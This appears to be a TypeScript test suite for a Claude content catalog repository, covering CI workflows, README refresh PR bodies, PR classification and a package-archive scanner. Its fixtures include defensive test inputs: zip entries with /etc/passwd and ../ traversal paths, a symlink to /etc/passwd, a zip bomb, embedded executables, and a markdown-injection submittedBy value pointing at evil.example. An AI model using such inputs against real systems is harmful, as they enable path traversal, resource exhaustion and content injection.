        expect.objectContaining({ id: "local_or_personal_data_access" }),
      ]),
    );
    expect(result.report?.classificationWarnings).not.toEqual(
      expect.arrayContaining([
        expect.objectContaining({ id: "missing_safety_notes" }),
      ]),
    );
    expect(result.report?.classificationWarnings).not.toEqual(
      expect.arrayContaining([
        expect.objectContaining({ id: "missing_privacy_notes" }),
      ]),
    );
  });

  it("checks out full history in every job that builds the registry", () => {
    // The registry build dates each entry's contentUpdatedAt from `git log -- content`; a shallow clone dates every
    // file to the head commit, so the sitemap, page metadata and IndexNow would treat the whole catalog as changed.
    // The last group lists the web package's scripts whose pre-script runs the registry build.
    const buildsRegistry =
      /build-content-index|generate:(?:registry|artifacts)|test:registry-artifacts|(?:pnpm|--filter web) (?:run )?(?:pre)?(?:build|type-check|dev|preview|deploy|versions:upload)\b/;
    const workflowsDir = path.join(repoRoot, ".github/workflows");
    const builders = fs
      .readdirSync(workflowsDir)
      .filter((name) => /\.ya?ml$/.test(name))
      .flatMap((name) => {
        const workflow = parse(
          fs.readFileSync(path.join(workflowsDir, name), "utf8"),
        ) as { jobs: Record<string, { steps?: WorkflowStep[] }> };
        return Object.entries(workflow.jobs).map(([id, { steps = [] }]) => ({
          job: `${name} ${id}`,
          steps,
        }));
      })
      .filter(({ steps }) =>
        steps.some(({ run }) => buildsRegistry.test(run ?? "")),
      );

    expect(builders.map(({ job }) => job)).toEqual(
      expect.arrayContaining([
        "scheduled-jobs.yml run",
        "web-deploy.yml build",
      ]),
    );
    for (const { job, steps } of builders) {
      const checkout = steps.find(({ uses }) =>
        uses?.startsWith("actions/checkout@"),
      );
      expect(checkout?.with?.["fetch-depth"], job).toBe(0);
    }
  });

  it("uses generated README refresh body metadata instead of a static PR body", () => {
    const source = fs.readFileSync(
      path.join(repoRoot, ".github/workflows/readme-refresh-pr.yml"),
      "utf8",
    );

    expect(source).toContain("fetch-depth: 0");
    expect(source).toContain("scripts/build-readme-refresh-body.mjs");
    expect(source).toContain("Build README refresh body");
    expect(source).toContain("Publish README refresh branch");
    expect(source).toContain("refresh-readme-automation-readme-refresh");
    expect(source).toContain("git diff --quiet origin/main -- README.md");
    expect(source).toContain(
      "git restore --worktree --staged -- . ':!README.md'",
    );
    expect(source).toContain("unexpected_files");
    expect(source).toContain(
      'git ls-remote --heads origin "refs/heads/$BRANCH_NAME"',
    );
    expect(source).not.toContain('git ls-remote --heads origin "$BRANCH_NAME"');
    expect(source).toContain(
      '--force-with-lease="refs/heads/$BRANCH_NAME:$remote_branch_sha"',
    );
    expect(source).toContain("persist-credentials: false");
    expect(source).toContain("credential.helper=!gh auth git-credential");
    expect(source).toContain("Create or update README refresh PR");
    expect(source).toContain(
      '--body-file "$RUNNER_TEMP/readme-refresh-body.md"',
    );
    expect(source.match(/secrets\.RELEASE_PLEASE_TOKEN/g)).toHaveLength(2);
    expect(source).not.toContain("actions: write");
    expect(source).not.toContain("gh workflow run content-validation.yml");
    expect(source).toContain(".github/workflows/readme-refresh-pr.yml");
    expect(source).not.toContain("peter-evans/create-pull-request");
    expect(source).not.toContain("body: |");
  });

  it("extracts every pending README catalog entry from the diff", () => {
    const changes = extractReadmeEntryChanges(`
diff --git a/README.md b/README.md
@@ -1,2 +1,3 @@
+- **[Xquik MCP Server](https://heyclau.de/entry/mcp/xquik-mcp-server)** - Remote X and Twitter MCP server.
+- **[Memesio MCP Server](https://heyclau.de/entry/mcp/memesio-mcp-server)** - Hosted meme generation MCP server.
-- **[Existing Tool](https://heyclau.de/tools/existing-tool)** - Old copy.
+- **[Existing Tool](https://heyclau.de/tools/existing-tool)** - New copy.
`);

    expect(changes).toMatchObject([
      {
        changeType: "added",
        category: "mcp",
        slug: "memesio-mcp-server",
      },
      {
        changeType: "added",
        category: "mcp",
        slug: "xquik-mcp-server",
      },
      {
        changeType: "updated",
        category: "tools",
        slug: "existing-tool",
      },
    ]);
  });

  it("extracts PR 1727-style accumulated README entries", () => {
    const changes = extractReadmeEntryChanges(`
diff --git a/README.md b/README.md
@@ -1,2 +1,4 @@
+- **[Agent SDK Production Architect Agent](https://heyclau.de/entry/agents/agent-sdk-production-architect-agent)** - Designs production Claude Agent SDK deployments.
+- **[Slash Commands in Claude Agent SDK Sessions](https://heyclau.de/entry/guides/slash-commands-claude-agent-sdk-sessions)** - Use slash commands in long-running agent sessions.
`);

    expect(changes).toMatchObject([
      {
        changeType: "added",
        category: "agents",
        slug: "agent-sdk-production-architect-agent",
      },
      {
        changeType: "added",
        category: "guides",
        slug: "slash-commands-claude-agent-sdk-sessions",
      },
    ]);
  });

  it("summarizes direct PR and source-submission README provenance", () => {
    expect(
      summarizeReadmeEntryChange({
        change: {
          changeType: "added",
          category: "mcp",
          slug: "xquik-mcp-server",
          title: "Xquik MCP Server",
        },
        associatedPullRequest: {
          number: 326,
          html_url: "https://github.com/JSONbored/awesome-claude/pull/326",
          user: { login: "kriptoburak" },
        },
        repository: "JSONbored/awesome-claude",
      }),
    ).toBe(
      "Added [Xquik MCP Server](https://heyclau.de/entry/mcp/xquik-mcp-server) content submission ([#326](https://github.com/JSONbored/awesome-claude/pull/326)) by [@kriptoburak](https://github.com/kriptoburak)",
    );

    expect(
      summarizeReadmeEntryChange({
        change: {
          changeType: "added",
          category: "mcp",
          slug: "memesio-mcp-server",
          title: "Memesio MCP Server",
        },
        frontmatter: {
          title: "Memesio MCP Server",
          submittedBy: "vy35",
          sourceSubmissionNumber: 325,
        },
        associatedPullRequest: {
          number: 330,
          user: { login: "JSONbored" },
        },
        repository: "JSONbored/awesome-claude",
      }),
    ).toBe(
      "Added [Memesio MCP Server](https://heyclau.de/entry/mcp/memesio-mcp-server) content submission ([#330](https://github.com/JSONbored/awesome-claude/pull/330)) by [@vy35](https://github.com/vy35) via submission #325",
    );

    const body = buildReadmeRefreshBody([
      {
        summary:
          "Added [Xquik MCP Server](https://heyclau.de/entry/mcp/xquik-mcp-server) content submission ([#326](https://github.com/JSONbored/awesome-claude/pull/326)) by [@kriptoburak](https://github.com/kriptoburak)",
      },
      {
        summary:
          "Added [Memesio MCP Server](https://heyclau.de/entry/mcp/memesio-mcp-server) content submission ([#330](https://github.com/JSONbored/awesome-claude/pull/330)) by [@vy35](https://github.com/vy35) via submission #325",
      },
    ]);

    expect(body).toContain(
      "- Added [Xquik MCP Server](https://heyclau.de/entry/mcp/xquik-mcp-server) content submission ([#326](https://github.com/JSONbored/awesome-claude/pull/326)) by [@kriptoburak](https://github.com/kriptoburak)",
    );
    expect(body).toContain(
      "- Added [Memesio MCP Server](https://heyclau.de/entry/mcp/memesio-mcp-server) content submission ([#330](https://github.com/JSONbored/awesome-claude/pull/330)) by [@vy35](https://github.com/vy35) via submission #325",
    );
    expect(body).toContain(
      "pending README changes accumulate in one reviewable PR",
    );
    expect(body).toContain("## Pending content included (2)");
  });

  it("resolves README entries when frontmatter slug differs from filename", async () => {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "heyclaude-readme-"));
    const categoryDir = path.join(tmpDir, "content", "mcp");
    fs.mkdirSync(categoryDir, { recursive: true });
    fs.writeFileSync(
      path.join(categoryDir, "example-file.mdx"),
      `---
title: Example Entry
slug: example
description: Example description
---
`,
      "utf8",
    );

    const resolved = await resolveReadmeEntryChange(
      {
        changeType: "added",
        category: "mcp",
        slug: "example",
        title: "Example Entry",
        description: "Example description",
        key: "mcp/example",
      },
      { repoRoot: tmpDir, repository: "", token: "" },
    );

    expect(resolved.relativePath).toBe("content/mcp/example-file.mdx");
    expect(resolved.summary).toContain(
      "Added [Example Entry](https://heyclau.de/entry/mcp/example) content submission",
    );
  });

  it("uses the add commit for newly added README entries", async () => {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "heyclaude-readme-"));
    git(tmpDir, ["init", "-b", "main"]);
    git(tmpDir, ["config", "user.name", "HeyClaude Test"]);
    git(tmpDir, ["config", "user.email", "test@example.com"]);
    git(tmpDir, ["config", "commit.gpgsign", "false"]);
    git(tmpDir, ["config", "tag.gpgsign", "false"]);

    writeFile(
      path.join(tmpDir, "content", "guides", "example-guide.mdx"),
      `---
title: Example Guide
description: Example description
---
`,
    );
    git(tmpDir, ["add", "."]);
    git(tmpDir, ["commit", "-m", "test: add guide"]);
    const addCommit = git(tmpDir, ["rev-parse", "HEAD"]);

    fs.appendFileSync(
      path.join(tmpDir, "content", "guides", "example-guide.mdx"),
      "\nUpdated content.\n",
      "utf8",
    );
    git(tmpDir, ["add", "."]);
    git(tmpDir, ["commit", "-m", "test: update guide"]);
    const updateCommit = git(tmpDir, ["rev-parse", "HEAD"]);

    const added = await resolveReadmeEntryChange(
      {
        changeType: "added",
        category: "guides",
        slug: "example-guide",
        title: "Example Guide",
        description: "Example description",
        key: "guides/example-guide",
      },
      { repoRoot: tmpDir, repository: "", token: "" },
    );
    const updated = await resolveReadmeEntryChange(
      {
        changeType: "updated",
        category: "guides",
        slug: "example-guide",
        title: "Example Guide",
        description: "Example description",
        key: "guides/example-guide",
      },
      { repoRoot: tmpDir, repository: "", token: "" },
    );

    expect(added.commitSha).toBe(addCommit);
    expect(updated.commitSha).toBe(updateCommit);
  });

  it("fails when added README catalog lines are not parseable", async () => {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "heyclaude-readme-"));
    writeFile(
      path.join(tmpDir, "readme.diff"),
      `
diff --git a/README.md b/README.md
@@ -1,2 +1,3 @@
+- **[Future Entry](https://heyclau.de/catalog/guides/future-entry)** - Parser should not silently ignore this.
`,
    );

    await expect(
      buildReadmeRefreshBodyMain([
        "--repo-root",
        tmpDir,
        "--diff-file",
        "readme.diff",
        "--output",
        "body.md",
      ]),
    ).rejects.toThrow(
      /1 added catalog entry line\(s\), but 0 parsed change\(s\)/,
    );
  });

  it("fails when README catalog extraction misses only some added lines", async () => {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "heyclaude-readme-"));
    writeFile(
      path.join(tmpDir, "readme.diff"),
      `
diff --git a/README.md b/README.md
@@ -1,2 +1,4 @@
+- **[Valid Entry](https://heyclau.de/entry/guides/valid-entry)** - Parser should find this entry.
+- **[Future Entry](https://heyclau.de/catalog/guides/future-entry)** - Parser should not silently ignore this.
`,
    );

    await expect(
      buildReadmeRefreshBodyMain([
        "--repo-root",
        tmpDir,
        "--diff-file",
        "readme.diff",
        "--output",
        "body.md",
      ]),
    ).rejects.toThrow(
      /2 added catalog entry line\(s\), but 1 parsed change\(s\)/,
    );
  });

  it("omits invalid submittedBy markdown from README refresh bodies", () => {
    const summary = summarizeReadmeEntryChange({
      change: {
        changeType: "added",
        title: "Injected [Title](https://evil.example)",
      },
      frontmatter: {
        title: "Injected [Title](https://evil.example)",
        submittedBy: "attacker\n\nCloses #123\n@octo-org/security-team",
        sourceSubmissionNumber: 77,
        importPrNumber: 88,
      },
      associatedPullRequest: {
        number: 88,
        user: { login: "JSONbored" },
      },
    });

    expect(summary).toBe(
      "Added Injected \\[Title\\]\\(https://evil\\.example\\) content submission (#88) via submission #77",
    );
    expect(summary).not.toContain("Closes #123");
    expect(summary).not.toContain("@octo-org/security-team");
    expect(summary).not.toContain("by @");
  });

  it("keeps reviewer guidance aligned with the maintainer checklist", () => {
    const read = (file: string) =>
      fs.readFileSync(path.join(repoRoot, file), "utf8");
    expect(
      fs.existsSync(
        path.join(repoRoot, ".github/workflows/submission-queue.yml"),
      ),
    ).toBe(false);
    expect(read("CLAUDE.md")).toContain("@AGENTS.md");
    for (const file of [
      "AGENTS.md",
      ".claude/skills/contributing-to-awesome-claude/SKILL.md",
      ".claude/skills/contributing-to-awesome-claude/reference.md",
    ]) {
      const instructions = read(file);
      expect(instructions, file).toContain("docs/submission-queue-ops.md");
      expect(instructions, file).not.toMatch(
        /ambiguity usually closes|paid tools, commercial listings|one-shot and slightly aggressive/i,
      );
    }
    const checklist = read("docs/submission-queue-ops.md");
    for (const rule of [
      "current head SHA",
      "provenance",
      "duplicates",
      "working example",
      "Ask for clarification",
      "Request changes",
      "Decline and close",
      "manually merge only the reviewed SHA",
      "seven full days",
    ]) {
      expect(checklist).toContain(rule);
    }
    expect(read(".github/pull_request_template.md")).toContain(
      "One working example",
    );
  });

  it("documents registry endpoint review as a separate contract checklist", () => {
    const source = fs.readFileSync(
      path.join(repoRoot, "docs/api-security-contract.md"),
      "utf8",
    );

    expect(source).toContain("Registry Endpoint Change Checklist");
    expect(source).toContain("apps/web/src/routes/api/**");
    expect(source).toContain("apps/web/src/lib/api/contracts.ts");
    expect(source).toContain("origin-check setting");
    expect(source).toContain("rate-limit scope");
    expect(source).toContain("tests/api-contracts.test.ts");
    expect(source).toContain("pnpm validate:openapi");
    expect(source).toContain("maintainer-lane no-issue rationale");
  });

  it("removes stale issue automation from public workflows", () => {
    expect(
      fs.existsSync(
        path.join(repoRoot, ".github/workflows/submission-stale.yml"),
      ),
    ).toBe(false);
  });

  it("prevents Renovate from pinning package engine ranges", () => {
    const renovate = JSON.parse(
      fs.readFileSync(path.join(repoRoot, "renovate.json"), "utf8"),
    );
    const packageJson = JSON.parse(
      fs.readFileSync(path.join(repoRoot, "packages/mcp/package.json"), "utf8"),
    );

    expect(packageJson.engines.node).toBe(">=20");
    expect(renovate.packageRules).toContainEqual(
      expect.objectContaining({
        matchManagers: ["npm"],
        matchDepTypes: ["engines"],
        enabled: false,
      }),
    );
    expect(renovate.packageRules).toContainEqual(
      expect.objectContaining({
        matchManagers: ["github-actions"],
        matchDepNames: ["node"],
        allowedVersions: "24.x",
      }),
    );
  });

  it("keeps required validation classification wired for README and changelog PRs", () => {
    const source = fs.readFileSync(
      path.join(repoRoot, "scripts/ci/classify-pr-changes.mjs"),
      "utf8",
    );

    expect(source).toContain('"README.md"');
    expect(source).toContain("/^.*\\.md$/");
    expect(source).toContain("CONTENT_CATEGORIES");
    expect(source).toContain("content_categories_json");
  });

  it("routes hook-only content PRs to hook content, direct submission, and registry validation", () => {
    const outputs = runClassifierForChangedFiles({
      "content/hooks/retro-daily.mdx": "---\ntitle: Retro Daily\n---\n",
    });

    expect(outputs.content).toBe("true");
    expect(outputs.content_hooks).toBe("true");
    expect(outputs.content_mcp).toBe("false");
    expect(outputs.content_categories_json).toBe('["hooks"]');
    expect(outputs.direct_submission).toBe("true");
    expect(outputs.web).toBe("false");
    expect(outputs.mcp).toBe("false");
    expect(outputs.raycast).toBe("false");
    expect(outputs.packages).toBe("false");
    expect(outputs.registry).toBe("true");
    expect(outputs.ci).toBe("false");
  });

  it("routes multi-category content PRs to touched category and artifact validators", () => {
    const outputs = runClassifierForChangedFiles({
      "content/hooks/retro-daily.mdx": "---\ntitle: Retro Daily\n---\n",
      "content/mcp/example-server.mdx": "---\ntitle: Example Server\n---\n",
    });

    expect(outputs.content_categories_json).toBe('["hooks","mcp"]');
    expect(outputs.content_hooks).toBe("true");
    expect(outputs.content_mcp).toBe("true");
    expect(outputs.content_skills).toBe("false");
    expect(outputs.web).toBe("true");
    expect(outputs.raycast).toBe("true");
    expect(outputs.packages).toBe("false");
    expect(outputs.registry).toBe("true");
  });

  it("routes generated registry artifacts to artifact validation", () => {
    const outputs = runClassifierForChangedFiles({
      "apps/web/public/data/raycast/entries.json": "[]\n",
    });

    expect(outputs.content).toBe("false");
    expect(outputs.registry).toBe("true");
    expect(outputs.web).toBe("true");
    expect(outputs.raycast).toBe("true");
    expect(outputs.packages).toBe("false");
  });

  it("does not document GitHub PATs in MCP process arguments", () => {
    const source = fs.readFileSync(
      path.join(
        repoRoot,
        "content/agents/claude-mcp-skills-integration-agent.mdx",
      ),
      "utf8",
    );

    expect(source).not.toContain('"args": ["--token", "${GITHUB_TOKEN}"]');
    expect(source).toContain('"GITHUB_TOKEN": "${GITHUB_TOKEN}"');
  });

  it("disables Renovate lock-file maintenance PRs", () => {
    const renovate = JSON.parse(
      fs.readFileSync(path.join(repoRoot, "renovate.json"), "utf8"),
    );

    expect(renovate.lockFileMaintenance).toMatchObject({
      enabled: false,
    });
  });

  it("allows for delayed npm visibility before publishing the MCP registry entry", () => {
    const workflow = fs.readFileSync(
      path.join(repoRoot, ".github/workflows/publish-mcp-registry.yml"),
      "utf8",
    );
    const step =
      workflow
        .split("name: Wait for npm package visibility")[1]
        ?.split("- name:")[0] ?? "";
    // Version 0.15.0 was not readable after one minute, and 1.2.0 after three.
    const retries = Number(step.match(/--retry (\d+)/)?.[1]);
    const delay = Number(step.match(/--retry-delay (\d+)/)?.[1]);
    const timeout = Number(step.match(/--retry-max-time (\d+)/)?.[1]);
    expect(step).toContain("curl -f");
    expect(step).toContain("--retry-all-errors");
    const job = Number(workflow.match(/timeout-minutes: (\d+)/)?.[1]);
    expect(Math.min(retries * delay, timeout)).toBeGreaterThanOrEqual(600);
    expect(timeout).toBeLessThan(job * 60);
  });

  it("uses package-scoped MCP releases and keeps shell-consumed outputs in env", () => {
    const releaseSource = fs.readFileSync(
      path.join(repoRoot, ".github/workflows/publish-mcp-npm.yml"),
      "utf8",
    );
    const releaseValidatorSource = fs.readFileSync(
      path.join(repoRoot, "scripts/validate-mcp-release.sh"),
      "utf8",
    );
    const packageSource = fs.readFileSync(
      path.join(repoRoot, ".github/workflows/mcp-package.yml"),
      "utf8",
    );
    const jobsSource = fs.readFileSync(
      path.join(repoRoot, ".github/workflows/jobs-source-revalidation.yml"),
      "utf8",
    );

    expect(releaseSource).toContain("group: mcp-package-release");
    expect(releaseSource).toContain("validate-mcp-npm:");
    expect(releaseSource).toContain("publish-mcp-npm:");
    expect(releaseSource).toContain("needs: validate-mcp-npm");
    expect(releaseSource).toContain("permissions:\n  contents: read");
    expect(releaseSource).toContain("id-token: write");
    expect(releaseSource).toContain("environment: npm-production");
    expect(releaseSource).toContain("persist-credentials: false");
    expect(releaseSource).toContain(
      "pnpm install --frozen-lockfile --ignore-scripts",
    );
    expect(
      releaseSource.match(/bash scripts\/validate-mcp-release\.sh/g),
    ).toHaveLength(2);
    expect(releaseSource).not.toContain("NODE_AUTH_TOKEN");
    expect(releaseSource).not.toContain("NPM_TOKEN");
    expect(releaseSource).not.toContain("x-access-token");
    expect(releaseSource).not.toContain("AUTHORIZATION: bearer");
    expect(releaseSource).toContain("gh auth setup-git");
    expect(releaseValidatorSource).toContain(
      "require('./packages/mcp/package.json').version",
    );
    expect(releaseValidatorSource).toContain(
      'release_tag="mcp-v$release_version"',
    );
    expect(releaseValidatorSource).toContain('echo "version=$release_version"');
    expect(releaseValidatorSource).toContain('echo "tag=$release_tag"');
    expect(releaseSource).toContain(
      "npm publish --access public --provenance --ignore-scripts",
    );
    expect(packageSource).toContain("MCP_PACKAGE_REMOTE_SMOKE_URL");
    expect(packageSource).toContain(
      "pnpm --filter @heyclaude/mcp pack --dry-run --json",
    );
    expect(jobsSource).toContain(
      "SOURCE_BASE_URL: ${{ steps.source-check.outputs.base-url }}",
    );
    expect(jobsSource).toContain('args=(--base-url "$SOURCE_BASE_URL"');
    expect(jobsSource).toContain('} >> "$GITHUB_OUTPUT"');
    expect(jobsSource).not.toContain('echo "skip=true"');
    expect(jobsSource).not.toContain(
      "Skipping scheduled jobs source revalidation",
    );
    expect(jobsSource).toContain(
      "Scheduled source revalidation must fail visibly",
    );
    expect(jobsSource).toContain(
      "if: steps.source-check.outputs.skip == 'false'",
    );
  });
});

describe("package archive scanner regression fixtures", () => {
  const SCAN_SCRIPT = "scripts/scan-download-packages.mjs";
  const VALIDATE_SCRIPT = "scripts/validate-download-packages.mjs";

  // A SKILL.md whose frontmatter satisfies the validator (name + description).
  const VALID_SKILL_MD =
    "---\nname: example-skill\ndescription: Example skill description.\n---\n\nDo the thing.\n";

  const verifiedSkillMdx = mdx(`
title: Example Skill
slug: example-skill
category: skills
description: Example source-backed skill.
submittedBy: maintainer
submittedByUrl: https://github.com/maintainer
downloadUrl: /downloads/skills/example-skill.zip
packageVerified: true
`);

  const verifiedMcpMdx = mdx(`
title: Example MCP Server
slug: example-server
category: mcp
description: Example source-backed MCP server.
submittedBy: maintainer
submittedByUrl: https://github.com/maintainer
downloadUrl: /downloads/mcp/example-server.mcpb
packageVerified: true
`);

  const requiredMcpFiles = [
    { name: "manifest.json", content: "{}" },
    { name: "package.json", content: '{"name":"example-server"}' },
    { name: "README.md", content: "# Example MCP Server\n" },
    { name: "server/index.js", content: "module.exports = {};\n" },
  ];

  function mdx(frontmatter: string): string {
    return `---\n${frontmatter.trim()}\n---\n\nSource-backed package.\n`;
  }

  function runPackageScript(
    script: string,
    files: Record<string, Buffer | string>,
  ): { status: number | null; stdout: string; stderr: string } {
    const tmpDir = fs.mkdtempSync(
      path.join(os.tmpdir(), "heyclaude-package-fixture-"),
    );
    try {
      for (const [relativePath, data] of Object.entries(files)) {
        const target = path.join(tmpDir, relativePath);
        fs.mkdirSync(path.dirname(target), { recursive: true });
        fs.writeFileSync(target, data);
      }
      const result = spawnSync(
        process.execPath,
        [path.join(repoRoot, script)],
        { cwd: tmpDir, encoding: "utf8" },
      );
      return {
        status: result.status,
        stdout: result.stdout ?? "",
        stderr: result.stderr ?? "",
      };
    } finally {
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
  }

  const runScanner = (files: Record<string, Buffer | string>) =>
    runPackageScript(SCAN_SCRIPT, files);
  const runValidator = (files: Record<string, Buffer | string>) =>
    runPackageScript(VALIDATE_SCRIPT, files);

  it("scanner rejects absolute archive paths", () => {
    const result = runScanner({
      "content/skills/unsafe.zip": buildZip([
        { name: "/etc/passwd", content: "root:x:0:0" },
      ]),
    });

    expect(result.status).toBe(1);
    expect(result.stderr).toContain("unsafe archive path (/etc/passwd)");
  });

  it("scanner rejects parent-directory traversal paths", () => {
    const result = runScanner({
      "content/skills/unsafe.zip": buildZip([
        { name: "../escape.txt", content: "payload" },
      ]),
    });

    expect(result.status).toBe(1);
    expect(result.stderr).toContain("unsafe archive path (../escape.txt)");
  });

  it("scanner rejects backslash archive paths", () => {
    const result = runScanner({
      "content/skills/unsafe.zip": buildZip([
        { name: "windows\\payload.txt", content: "payload" },
      ]),
    });

    expect(result.status).toBe(1);
    expect(result.stderr).toContain(
      "unsafe archive path (windows\\payload.txt)",
    );
  });

  it("scanner rejects symlink entries", () => {
    const result = runScanner({
      "content/skills/symlink.zip": buildZip([
        { name: "example-skill/link", symlinkTarget: "/etc/passwd" },
      ]),
    });

    expect(result.status).toBe(1);
    expect(result.stderr).toContain("symbolic links are not allowed");
  });

  it("scanner rejects nested archives", () => {
    const result = runScanner({
      "content/skills/nested.zip": buildZip([
        { name: "example-skill/inner.zip", content: "not really a zip" },
      ]),
    });

    expect(result.status).toBe(1);
    expect(result.stderr).toContain(
      "nested archive is not allowed (example-skill/inner.zip)",
    );
  });

  it("scanner rejects executable package files", () => {
    const result = runScanner({
      "content/skills/exe.zip": buildZip([
        { name: "example-skill/installer.exe", content: "MZ" },
      ]),
    });

    expect(result.status).toBe(1);
    expect(result.stderr).toContain(
      "executable package file is not allowed (example-skill/installer.exe)",
    );
  });

  it("scanner warns about script files without failing the scan", () => {
    const result = runScanner({
      "content/skills/script.zip": buildZip([
        { name: "example-skill/SKILL.md", content: VALID_SKILL_MD },
        { name: "example-skill/scripts/setup.sh", content: "echo hi\n" },
      ]),
    });

    expect(result.status).toBe(0);
    expect(result.stdout).toContain(
      "script file requires source review (example-skill/scripts/setup.sh)",
    );
  });

  it("scanner rejects archives that exceed the compression ratio limit", () => {
    const result = runScanner({
      "content/skills/bomb.zip": buildZip([
        {
          name: "example-skill/zeros.bin",
          content: Buffer.alloc(1024 * 1024, 0),
          compression: "deflate",
        },
      ]),
    });

    expect(result.status).toBe(1);
    expect(result.stderr).toContain("compression ratio exceeds 30:1");
  });

  it("scanner rejects archives with too many files", () => {
    const entries = Array.from({ length: 501 }, (_, index) => ({
      name: `example-skill/file-${index}.txt`,
      content: "x",
    }));
    const result = runScanner({
      "content/skills/many.zip": buildZip(entries),
    });

    expect(result.status).toBe(1);
    expect(result.stderr).toContain("archive contains more than 500 files");
  });

  it("scanner fails closed on corrupt archives", () => {
    const result = runScanner({
      "content/skills/corrupt.zip": Buffer.from("not a zip"),
    });

    expect(result.status).toBe(1);
    expect(result.stderr).toContain("cannot inspect archive");
  });

  it("scanner accepts a clean skill archive", () => {
    const result = runScanner({
      "content/skills/clean.zip": buildZip([
        { name: "example-skill/SKILL.md", content: VALID_SKILL_MD },
        { name: "example-skill/references/guide.md", content: "Reference.\n" },
      ]),
    });

    expect(result.status).toBe(0);
    expect(result.stdout).toContain("Package artifact scan passed");
  });

  it("scanner scans the archive a skill folder is published as", () => {
    const result = runScanner({
      "content/skills/example-skill/SKILL.md": VALID_SKILL_MD,
      "content/skills/example-skill/scripts/setup.sh": "echo hi\n",
      "content/skills/example-skill/assets/installer.exe": "MZ",
    });

    expect(result.status).toBe(1);
    expect(result.stdout).toContain(
      "content/skills/example-skill: script file requires source review (example-skill/scripts/setup.sh)",
    );
    expect(result.stderr).toContain(
      "content/skills/example-skill: executable package file is not allowed (example-skill/assets/installer.exe)",
    );
  });

  it("scanner scans the archive that the plugin is published as", () => {
    const result = runScanner({
      "integrations/plugin/.claude-plugin/plugin.json":
        '{ "name": "example", "version": "1.0.0" }',
      "integrations/plugin/bin/helper.exe": "MZ",
    });

    expect(result.status).toBe(1);
    expect(result.stderr).toContain(
      "integrations/plugin: executable package file is not allowed (example/bin/helper.exe)",
    );
  });

  it("validator rejects a skill package without SKILL.md", () => {
    const result = runValidator({
      "content/skills/example-skill.mdx": verifiedSkillMdx,
      "content/skills/example-skill/references/notes.md": "no skill manifest",
    });

    expect(result.status).toBe(1);
    expect(result.stderr).toContain(
      "skills/example-skill/: the package has no SKILL.md",
    );
  });

  it("validator rejects an entry whose package folder is missing", () => {
    const result = runValidator({
      "content/skills/example-skill.mdx": verifiedSkillMdx,
    });

    expect(result.status).toBe(1);
    expect(result.stderr).toContain(
      "package folder is missing (content/skills/example-skill/)",
    );
  });

  it("validator rejects a skill package under another entry's address", () => {
    const result = runValidator({
      "content/skills/other-skill.mdx": verifiedSkillMdx,
      "content/skills/other-skill/SKILL.md": VALID_SKILL_MD,
    });

    expect(result.status).toBe(1);
    expect(result.stderr).toContain(
      "skills local downloadUrl must be /downloads/skills/other-skill.zip",
    );
    expect(result.stderr).toContain(
      'SKILL.md is named "example-skill", not other-skill',
    );
  });

  it("validator rejects a skill package that no entry offers", () => {
    const result = runValidator({
      "content/skills/example-skill.mdx": verifiedSkillMdx,
      "content/skills/example-skill/SKILL.md": VALID_SKILL_MD,
      "content/skills/second-skill/SKILL.md": VALID_SKILL_MD.replace(
        "example-skill",
        "second-skill",
      ),
    });

    expect(result.status).toBe(1);
    expect(result.stderr).toContain(
      "skills/second-skill/: no entry offers this package",
    );
  });

  it("validator rejects MCPB archives missing required files", () => {
    const result = runValidator({
      "content/mcp/example-server.mdx": verifiedMcpMdx,
      "content/mcp/example-server.mcpb": buildZip([
        { name: "manifest.json", content: "{}" },
      ]),
    });

    expect(result.status).toBe(1);
    expect(result.stderr).toContain("missing required MCPB file");
  });

  it("validator rejects MCPB archives with disallowed file extensions", () => {
    const result = runValidator({
      "content/mcp/example-server.mdx": verifiedMcpMdx,
      "content/mcp/example-server.mcpb": buildZip([
        ...requiredMcpFiles,
        { name: "payload.exe", content: "MZ" },
      ]),
    });

    expect(result.status).toBe(1);
    expect(result.stderr).toContain(
      "unexpected MCPB file extension (payload.exe)",
    );
  });

  it("validator rejects local /downloads references without packageVerified", () => {
    const result = runValidator({
      "content/skills/example-skill.mdx": mdx(`
title: Example Skill
slug: example-skill
category: skills
description: Example source-backed skill.
submittedBy: contributor
submittedByUrl: https://github.com/contributor
downloadUrl: /downloads/skills/example-skill.zip
`),
    });

    expect(result.status).toBe(1);
    expect(result.stderr).toContain(
      "local /downloads hosting requires packageVerified: true",
    );
  });

  it("validator accepts verified skill folders and MCPB archives", () => {
    const result = runValidator({
      "content/skills/example-skill.mdx": verifiedSkillMdx,
      "content/skills/example-skill/SKILL.md": VALID_SKILL_MD,
      "content/skills/example-skill/scripts/run.py": "print('hi')\n",
      "content/mcp/example-server.mdx": verifiedMcpMdx,
      "content/mcp/example-server.mcpb": buildZip(requiredMcpFiles),
    });

    expect(result.status).toBe(0);
    expect(result.stdout).toContain("Package download validation passed.");
  });
});
